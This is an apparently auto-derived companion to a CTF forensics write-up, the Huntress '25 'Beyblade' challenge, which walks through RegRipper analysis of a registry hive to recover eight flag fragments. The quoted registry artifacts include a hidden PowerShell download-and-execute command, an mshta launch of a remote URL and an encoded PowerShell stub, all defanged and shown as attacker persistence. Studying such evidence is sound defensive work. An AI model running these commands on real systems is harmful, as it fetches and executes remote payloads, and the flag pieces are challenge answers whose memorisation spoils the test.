# Beyblade

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C1AB7632B79BF1E`
> Repository: JoeLipinski/CTF-Writeups
> Original path: markdown/Huntress '25/Day 14/🔍 Beyblade.md
> Source: https://github.com/JoeLipinski/CTF-Writeups/blob/5252d88d73c4d69499573bae113eeee6ccca2699/markdown/Huntress%20'25/Day%2014/🔍%20Beyblade.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Introduction 2. Setup 3. Reconnaissance 4. Enumeration 5. Exploitation 6. Post-Exploitation/Flag 7. Lessons Learned 8. References

## Concept

First, we need to understand what type of file we're dealing with. Output: Findings: The file is a Windows registry hive Based on the challenge context, this is likely an NTUSER.DAT hive (user registry) Registry hives contain persistence mechanisms, user activities, and configuration data Perfect target for RegRipper analysis

## Objective

Reproduce the documented solution for Beyblade and recover the flag.

## Prerequisites

- Operating System: macOS (or any OS with RegRipper installed) Tools Used: RegRipper - Windows Registry parsing tool Text editor or grep for searching output Terminal for command-line operations Files Provided: beyblade.zip (password protected with password: <REDACTED_SECRET> Contains: beyblade (Windows registry hive file - NTUSER.DAT) Installation of RegRipper (if needed): Install: sudo apt-get install regripper

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Introduction
- Initial File Analysis
- Running RegRipper
- Initial Output Review

## Tools

python, file, git

## Phases

### analysis: Introduction

Objective: Extract and reassemble an MD5 hash split into 8 pieces scattered throughout a Windows registry hive file. The flag format is <REDACTED_FLAG>. Description: This forensics challenge involves analyzing a Windows NTUSER.DAT registry hive file that has been compromised by a threat actor. The challenge prompt contains a clever wordplay hint: "Some threat actor sure did let it rip on this host!" - referencing both the Beyblade anime catchphrase and t

Documented artifact:
Sheesh! Some threat actor sure did let it rip on this host! We've been able to uncover a file that may help with incident response.

NOTE
The password to the ZIP archive is beyblade.
This challenge has the flag MD5 hash value separated into chunks. You must uncover all of the different pieces and put them together with the <REDACTED_FLAG> suffix to submit.

### analysis: Initial File Analysis

First, we need to understand what type of file we're dealing with. Output: Findings: The file is a Windows registry hive Based on the challenge context, this is likely an NTUSER.DAT hive (user registry) Registry hives contain persistence mechanisms, user activities, and configuration data Perfect target for RegRipper analysis

```bash
# Extract the archive
unzip beyblade.zip
# Password: <REDACTED_SECRET>

# Check file type
file beyblade
```

**Expected:** beyblade: MS Windows registry file, NT/2000 or above

### analysis: Running RegRipper

RegRipper will parse the registry hive and extract valuable forensic artifacts using various plugins. What RegRipper Does: Runs multiple plugins against the registry hive Extracts user activities, autostart locations, recently accessed files, URLs, and more Outputs human-readable text with timestamps and registry paths

```bash
# Run RegRipper on the hive file
rip.pl -r beyblade -f ntuser > regripper.txt

# Alternative syntax depending on RegRipper version
regripper -r beyblade -p ntuser > regripper.txt
```

### analysis: Initial Output Review

The output file (regripper.txt) contains 701 lines of parsed registry data. Let's search for potential flag pieces. Interesting Discoveries: We find several suspicious entries with different naming conventions: hash-value-2-8_5cd4 piece:4/8-b34a chunk+3of8:6d7b shard(6/8)-315a component#7of8-99bb segment-8-of-8=58de fragment-5_of_8-0d9c _value_1_of_8-47cb These appear to be the 8 pieces of the MD5 hash!

```bash
# Search for keywords related to the challenge
grep -i "chunk\|piece\|hash\|segment\|shard\|fragment\|component" regripper.txt
```

**Expected:** output file (regripper.

### analysis: Piece 1 of 8

Location: Line 497 - Windows Run Registry Key Significance: Found in autostart location - common persistence mechanism for malware

```bash
# Search for piece 1
grep -E "1/8|1of8|1_of_8|_value_1" regripper.txt
```

### analysis: Piece 1 of 8 (command 2)

Location: Line 497 - Windows Run Registry Key Significance: Found in autostart location - common persistence mechanism for malware

Documented artifact:
Software\Microsoft\Windows\CurrentVersion\Run
LastWrite Time 2025-09-27 19:16:09Z
  Windows Update Monitor - powershell -nop -w hidden -c iwr http://cdn.update-catalog[.]com/agent?v=1 -UseBasicParsing|iex ; # _value_1_of_8-47cb

### analysis: Piece 2 of 8

Location: Line 506 - RunOnce Registry Key Significance: RunOnce persistence with MSHTA (Living off the Land Binary)

```bash
# Search for piece 2
grep -E "2/8|2of8|2_of_8" regripper.txt
```

### analysis: Piece 2 of 8 (command 2)

Location: Line 506 - RunOnce Registry Key Significance: RunOnce persistence with MSHTA (Living off the Land Binary)

Documented artifact:
Software\Microsoft\Windows\CurrentVersion\RunOnce
LastWrite Time 2025-09-27 19:16:23Z
  OneDrive Setup - cmd /c start /min mshta about:location='http://telemetry.sync-live[.]net/bootstrap?stage=init&note=hash-value-2-8_5cd4'

### analysis: Piece 3 of 8

Location: Line 607 - Internet Explorer TypedURLs Significance: Manually typed URL - indicates user or malware activity

```bash
# Search for piece 3
grep -E "3/8|3of8|3_of_8" regripper.txt
```

### analysis: Piece 3 of 8 (command 2)

Location: Line 607 - Internet Explorer TypedURLs Significance: Manually typed URL - indicates user or malware activity

Documented artifact:
TypedURLs
Software\Microsoft\Internet Explorer\TypedURLs
LastWrite Time 2025-09-27 19:16:23Z
  url1 -> http://auth.live-sync[.]net/login?session=chunk+3of8:6d7b

### analysis: Piece 4 of 8

Location: Line 536 - RunMRU (Run dialog history) Significance: Run dialog history - shows PowerShell command execution

```bash
# Search for piece 4
grep -E "4/8|4of8|4_of_8" regripper.txt
```

### analysis: Piece 4 of 8 (command 2)

Location: Line 536 - RunMRU (Run dialog history) Significance: Run dialog history - shows PowerShell command execution

Documented artifact:
Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
LastWrite Time 2025-09-27 19:16:23Z
MRUList = 
r1   powershell.exe -e JABNAE0A; ## piece:4/8-b34a

## Source

- Repository: `JoeLipinski/CTF-Writeups`
- Path: `markdown/Huntress '25/Day 14/🔍 Beyblade.md`
- Commit: `5252d88d73c4d69499573bae113eeee6ccca2699`
- URL: https://github.com/JoeLipinski/CTF-Writeups/blob/5252d88d73c4d69499573bae113eeee6ccca2699/markdown/Huntress%20'25/Day%2014/🔍%20Beyblade.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
